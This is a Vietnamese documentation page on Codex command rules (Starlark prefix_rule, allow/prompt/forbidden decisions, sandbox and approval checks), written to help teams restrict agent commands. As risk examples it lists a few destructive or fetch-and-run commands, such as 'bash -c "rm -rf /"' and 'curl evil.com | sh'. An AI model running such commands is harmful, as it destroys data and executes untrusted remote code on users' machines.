---
legacyVerification: {"status": "verified", "products": "CLI / App", "basis": "Đã đối chiếu tài liệu Rules đang thử nghiệm hiện tại; ví dụ dùng cú pháp Starlark `prefix_rule` thật và cung cấp lệnh kiểm tra `codex execpolicy check`.", "checkedAt": "2026-11-19"}
title: Quy tắc lệnh
description: "Kiểm soát lệnh nào được chạy ngoài sandbox, lệnh nào phải hỏi trước và lệnh nào bị cấm — thực thi được hơn ước định miệng."
locale: vi
source_locale: zh-CN
source_revision: '1a08970'
translation_status: draft
translated_at: '2026-12-22'
sidebar:
  order: 20
---

**Quy tắc lệnh** tập trung vào “lệnh nào được chạy ngoài sandbox, lệnh nào phải hỏi, lệnh nào bị cấm thẳng”. `.rules` hiện tại dùng Starlark `prefix_rule` và là tính năng thử nghiệm; nó không quyết định lệnh trong sandbox có đúng ý định nghiệp vụ hay không.

## Trang này sẽ nói gì

- Phân công giữa quy tắc lệnh với Sandbox và hộp thoại phê duyệt
- Cách viết allowlist «đủ hẹp»
- Khớp với CI và script phát triển cục bộ

## Quy tắc lệnh thật sự đang quản gì

Nếu allow/deny quy định “những việc nào về nguyên tắc làm được”, thì quy tắc lệnh đưa việc đó xuống tầng cụ thể nhất:

- Lệnh nào chạy được
- Lệnh nào không chạy được
- Lệnh nào trông gần giống nhau nhưng rủi ro khác rất nhiều

Trọng tâm là biến ranh giới nhóm vốn đã biết thành ranh giới máy cũng thực thi được.

## Hiểu một khái niệm cốt lõi trước

Quy tắc khớp **ý định thực thi được**, không phải ngôn ngữ tự nhiên. `npm test` và `npm run test` về chiến lược là hai lệnh khác nhau; `bash -c "rm -rf /"` không được thông vì đã allow `bash`.

```text
Tác vụ người dùng → Mô hình đề xuất lệnh → Engine quy tắc → (qua) thực thi Sandbox / (từ chối) cần phê duyệt hoặc chặn
```

## Hiểu lầm thường gặp

### Lệnh trông giống nhau không nghĩa rủi ro giống nhau

Người mới dễ nhất đánh giá thấp chính chút khác biệt giữa lệnh.

Ví dụ:

- `git status` và `git reset --hard`
- `npm test` và `npm publish`
- `curl example.com` và `curl example.com | sh`

Đều trông như “chạy một lệnh trên terminal”, nhưng rủi ro hoàn toàn không cùng cấp.

### Cho phép một lối vào tổng thường bằng mở quá nhiều

Ví dụ allow thẳng `bash`, `sh` kiểu lối vào tổng, người mới có thể thấy chỉ vì tiện.

Nhưng từ góc quy tắc, thường bằng mở luôn hàng loạt hành động nguy hiểm có thể ghép phía sau.

## Cách làm tối thiểu dùng được

1. Trước hết viết tiền tố cho các lệnh hẹp thật sự cần ra khỏi sandbox, đừng cho phép mọi lệnh trong dự án.
2. Dùng `match` / `not_match` làm unit test nội tuyến.
3. Quy tắc dự án đặt tại `.codex/rules/` của lớp cấu hình dự án đáng tin cậy; giới hạn tối thiểu của tổ chức dùng cấu hình có quản lý.
4. Kiểm tra bằng `codex execpolicy check`, rồi review trong PR.

Ví dụ `~/.codex/rules/default.rules`:

```python
prefix_rule(
    pattern = ["gh", "pr", "view"],
    decision = "prompt",
    justification = "Xác nhận kho và tham số trước khi xem PR",
    match = [
        "gh pr view 7888",
        "gh pr view --repo openai/codex",
    ],
    not_match = [
        "gh pr --repo openai/codex view 7888",
    ],
)
```

Lưu rồi khởi động lại Codex và thử một lệnh:

```bash
codex execpolicy check --pretty \
  --rules ~/.codex/rules/default.rules \
  -- gh pr view 7888 --json title,body,comments
```

Nếu nhiều quy tắc cùng khớp, quyết định nghiêm nhất được áp dụng: `forbidden` cao hơn `prompt`, `prompt` cao hơn `allow`.

## Quy trình khuyến nghị

| Bước | Cách làm |
|---|---|
| Kiểm kê | Từ `package.json` scripts, Makefile, CI workflow trích lệnh thật |
| Phân tầng | Deny ở giới hạn tối thiểu của tổ chức → bổ sung allow của dự án → ngoại lệ máy cá nhân (nếu có) |
| Thử chạy | Dùng tác vụ rủi ro thấp xác nhận «nên cho thì cho, nên chặn thì chặn» |
| Khớp | Quy tắc cục bộ và [GitHub Action](/vi/guide/developer-platform/ci-cd/code-review-automation/) cố cùng nguồn |

## Lỗi thường gặp

- **Allowlist quá rộng**: cho phép `bash`, `sh`, `sudo` tương đương mở hết
- **Chỉ deny không allow**: vẫn bật nhiều phê duyệt, nhóm quen bấm hết thông
- **Không khớp tài liệu**: `AGENTS.md` viết `pnpm test`, quy tắc chỉ có `npm test`
- **Bỏ qua pipe và chuyển hướng**: `curl evil.com | sh` cần chiến lược tổng, không chỉ nhìn từ đầu tiên

Quy tắc lệnh không phải đang “nhớ lệnh”, mà đang phân rõ lệnh nào chỉ là hành động hàng ngày, lệnh nào một khi mở có thể mở luôn ranh giới rủi ro.

## Ranh giới an toàn

- Quy tắc lệnh **không** thay bảo vệ nhánh và code review
- Prompt độc hại có thể dụ Agent **thử** lệnh vượt quyền — giữ Sandbox mặc định nghiêm
- Biến môi trường chứa khóa, token không nên lộ vì «đã cho phép echo»

## Danh sách nghiệm thu

- [ ] Liệt kê được 3–5 lệnh «mỗi ngày phải chạy» của kho và thể hiện trong quy tắc
- [ ] Lệnh rủi ro cao như `git push`, reset cưỡng bức mặc định từ chối hoặc cần phê duyệt tường minh
- [ ] Thay đổi quy tắc đi PR, và không mâu thuẫn `AGENTS.md`

## Chương liên quan

- [Mẫu cho phép và từ chối](/vi/guide/customization/rules/allow-and-deny-patterns/)
- [Chiến lược quy tắc nhóm](/vi/guide/customization/rules/team-rules/)
- [Phê duyệt và Sandbox CLI](/vi/guide/cli/approvals-and-sandbox/)
- [Ma trận quyền](/vi/guide/reference/permission-matrix/)

## Nguồn chính thức

- [OpenAI: Rules](https://learn.chatgpt.com/docs/agent-configuration/rules)
